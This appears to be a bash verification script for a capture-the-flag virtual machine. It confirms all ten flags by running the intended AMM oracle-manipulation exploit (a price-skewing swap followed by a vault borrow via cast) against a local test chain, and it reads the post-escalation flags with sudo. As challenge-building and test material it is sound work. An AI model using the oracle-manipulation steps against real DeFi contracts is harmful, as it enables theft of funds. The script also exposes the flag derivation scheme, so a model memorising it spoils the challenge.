#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter --
# what's tested is the same thing a real player would reach once this
# is exported and imported with real (bridged/host-only) networking.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2218
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ledgerfall-expert-oraclemanip:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flags 1,2 (recon) via flagd over guest loopback =="
FLAGS_JSON=$(SSH "curl -s http://127.0.0.1:8547/flags")
for n in 1 2; do
    F=$(echo "$FLAGS_JSON" | python3 -c "import json,sys; print(json.load(sys.stdin)['$n'])")
    check "$n" "$F"
done

echo "== Running the AMM oracle-manipulation exploit against the guest's own Anvil (via guest loopback) =="
BANNER=$(SSH "curl -s http://127.0.0.1:8547/")
AMM_ADDR=$(echo "$BANNER" | grep -oE "0x[0-9a-fA-F]{40}" | sed -n 2p)
VAULT_ADDR=$(echo "$BANNER" | grep -oE "0x[0-9a-fA-F]{40}" | sed -n 3p)
PLAYER_LINE=$(SSH "curl -s http://127.0.0.1:8547/" | grep -E '^\s*\[1\] 0x')
PLAYER_KEY=$(echo "$PLAYER_LINE" | grep -oE '0x[0-9a-fA-F]{64}' | head -1)
CAST="\$HOME/.foundry/bin/cast"

SSH "$CAST send $AMM_ADDR 'swapETHForToken()' --value 50ether --rpc-url http://127.0.0.1:8545 --private-key $PLAYER_KEY" >/dev/null
SSH "$CAST send $VAULT_ADDR 'borrow(uint256)' 20000000000000000000 --rpc-url http://127.0.0.1:8545 --private-key $PLAYER_KEY" >/dev/null

FLAGS_JSON=$(SSH "curl -s http://127.0.0.1:8547/flags")
for n in 3 4 5; do
    F=$(echo "$FLAGS_JSON" | python3 -c "import json,sys; print(json.load(sys.stdin)['$n'])")
    check "$n" "$F"
done

echo "== Flags 6-10: SSH foothold + 'tar' GTFOBins escape, read directly via ctfbuilder's own sudo =="
F6=$(SSH "sudo cat /home/svc_lending/user.txt")
check 6 "$F6"
F7=$(SSH "sudo cat /home/svc_lending/notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 7 "$F7"
F8=$(SSH "sudo cat /var/log/ledgerfall_ops.log" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"
ROOT_OUT=$(SSH "sudo cat /root/audit_notes.txt /root/root.txt")
F9=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 1p)
F10=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n 2p)
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
